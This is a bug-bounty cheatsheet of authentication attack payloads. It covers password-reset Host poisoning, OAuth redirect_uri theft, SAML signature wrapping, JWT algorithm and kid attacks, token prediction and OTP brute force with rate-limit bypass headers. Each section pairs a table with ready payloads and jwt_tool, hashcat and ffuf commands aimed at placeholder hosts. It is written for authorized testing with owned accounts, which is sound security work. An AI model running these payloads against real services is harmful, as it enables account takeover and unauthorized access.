<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# Auth payload cheatsheet

## When to use
Use this when the target issues or changes identity: login, registration, password reset, email change, MFA, OAuth/OIDC, SAML SSO, JWT sessions, or invite links. The signal is a token, identifier, or assertion crossing a trust boundary. Test with two accounts you own, A (attacker) and B (victim), and prove that B's session or data is reachable from A.

## Canary
- Tag every injected value with a random per-test string such as `hxk7q2x9` in usernames, emails, state, and token fields; never reuse the tag.
- For reset poisoning and OAuth use a unique OOB host per attempt (`hxk7q2x9.oob.example`) so each callback identifies the flow that fired.

## Account takeover
| Context | Try | Proves |
|---|---|---|
| Reset mail built from the request host | `Host`, `X-Forwarded-Host`, `X-Host`, or a dual Host on `/forgot-password` | The email you receive contains a live reset link at your OOB host |
| Token exposed to third parties | Open B's reset page, then load an off-origin asset | The Referer your listener receives carries B's token |
| Email change without step-up | PATCH B's user with the attacker email from A's session | A reset mail reaches the attacker with no old-address confirmation |
| Weak or reusable tokens | Sample entropy, test expiry, reuse, and cross-account swap | A fresh guess or B's token resets an account |

```
POST /forgot-password
Host: hxk7q2x9.oob.example
X-Forwarded-Host: hxk7q2x9.oob.example
email=victim@example.invalid

email=victim@example.invalid&email=attacker@example.invalid
{"email":["victim@example.invalid","attacker@example.invalid"]}
email=victim@example.invalid%0A%0Dcc:attacker@example.invalid
```
Confirm: take over B from a clean browser. A real mail arriving at your OOB host with a token that resets B is proof; a reflected Host header is not.

## OAuth
| Context | Try | Proves |
|---|---|---|
| redirect_uri allowlist | Swap host, subdomain, path, and scheme; encoded and userinfo variants | The auth code or token arrives at a host you control |
| Missing or weak state | Replay the callback without state, or fix state across sessions | The victim's code is bound to the attacker's pending login |
| Code reuse or weak binding | Exchange one code twice; exchange B's code from A's client | A second exchange succeeds or issues B's token |
| Scope confusion | Change scope while changing redirect_uri (`scope=a`) | Validation is skipped and the changed redirect is honored |

```
redirect_uri=https://hxk7q2x9.oob.example/cb
redirect_uri=https://target.example@hxk7q2x9.oob.example/cb
redirect_uri=https://target.example.hxk7q2x9.oob.example/cb
redirect_uri=https://target.example/cb/../../hxk7q2x9
```
Confirm: the code must land in your listener and exchange for B's token. A redirect that reflects but pins the exchange server-side is not theft.

## SAML
| Context | Try | Proves |
|---|---|---|
| Signature not required | Strip `ds:Signature` and set NameID to your B test user | The SP issues a session for B |
| Signature wrapping | Clone the Assertion before, after, or inside the signed node (XSW1 to XSW8) | The SP verifies the signed node but reads your unsigned NameID |
| Comment truncation | `victim@example.invalid<!--hxk7q2x9-->.evil.example` in NameID | The parser truncates at the comment and maps you to victim |
| Parser differential | Entity expansion or namespace shifts the signed content | Two parsers resolve different assertions |

```
<saml2:NameID>victim@example.invalid<!--hxk7q2x9-->.evil.example</saml2:NameID>
<!-- signed benign Assertion, unsigned sibling with NameID=admin -->
```
Confirm: complete login as B on the SP from a clean browser. An error page or a 200 on the ACS endpoint is not proof.

## Auth bypass and JWT
| Context | Try | Proves |
|---|---|---|
| Algorithm trust | `alg` none, None, NONE with an empty signature; RS256 to HS256 signed with the public key | A forged token reaches a B-only endpoint |
| Key selection headers | `jku`/`x5u` to your JWKS, embedded `jwk`, `kid` path traversal or SQLi | The server verifies with a key you chose |
| Weak HMAC secret | `hashcat -m 16500` against the token | A cracked secret lets you mint an admin token |
| Loose comparison | PHP `0e` magic hashes, `0 == "string"`, array-to-scalar | The check passes with a canary credential |

```
{"alg":"none","typ":"JWT"}.{"sub":"hxk7q2x9"}.
python3 jwt_tool.py <JWT> -X k -pk public.pem
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
MD5 magic pair: 240610708 and QNKCDZO (both hashes start with 0e)
```
Confirm: the forged identity must perform an action as B, such as reading `/api/users/B`. Decoding a token or seeing its claims echoed is not impact.

## Insecure randomness
| Context | Try | Proves |
|---|---|---|
| Time-seeded token | Collect tokens, reverse `uniqid`, `mt_rand`, or timestamps, regenerate around issue time | You reproduce a live token for B |
| Predictable object ids | Mongo ObjectId timestamp/process/counter; UUIDv1 time and node | You increment or regenerate B's identifier |
| Short numeric reset code | Six-digit OTP with no real throttle | A fresh correct guess lands inside the allowed window |

```
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37
reset-tolkien detect <token> -d "<server date>" --token-format="uniqid"
hashcat -a 0 -m 16500 token.jwt wordlist.txt
```
Confirm: the regenerated value is accepted by the live endpoint for B. Statistical bias alone is not a finding.

## Brute force
| Context | Try | Proves |
|---|---|---|
| Password login | Small targeted list; measure body, status, and timing variants | A valid credential for B confirmed by a real session |
| OTP or reset code | Sequential range at low concurrency; stop on acceptance | A session or reset as B |
| Rate-limit scoping | Rotate `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`; pipeline requests | Attempts beyond the claimed limit still evaluate |
| Lockout versus throttle | Alternate correct and wrong attempts, low and slow | The control account still reaches the auth check |

```
ffuf -u https://target.example/api/otp -X POST -H "Content-Type: application/json" \
  -d '{"account":"victim@example.invalid","code":"FUZZ"}' -w codes.txt -mc 200 -fr "invalid"
X-Forwarded-For: 198.51.100.77
X-Real-IP: 198.51.100.77
```
Confirm: a successful authentication or reset of B, not merely avoiding a 429. Re-run one known-good attempt afterward as the control.

## Encoding and bypasses
- Host variants: trailing dot, port, case change, IPv4/IPv6 literal, `user@host`.
- Reset fields: duplicate `email`, array, comma, space, pipe, `%0a%0dcc`, `%0a%0dbcc`.
- OAuth redirects: backslash, `//host`, encoded slashes, path traversal, trailing dot.
- JWT: algorithm case, empty signature, `kid` traversal, `jku` with your JWKS.
- Type juggling: `0e` strings, `[]` for hash functions, `true`/`0` comparisons.
- Rate limits: header rotation, new cookies, HTTP/1.1 pipelining, slow low-volume runs.

## False positives and traps
- Reflected Host header with no readable email; the link may be server-pinned.
- Reset mail sent to B but the token is bound to the requester session or IP.
- OAuth redirect echo without a code reaching your listener.
- SAML signature errors treated as bypass; only a real B session counts.
- JWT claim edits the backend ignores because the cookie session is authoritative.
- A rate-limit or lockout gap with no credential or OTP reached.

## Write-back
```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method <M> --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class ... --asset ...` and `hx report new --finding <F-ID>`.
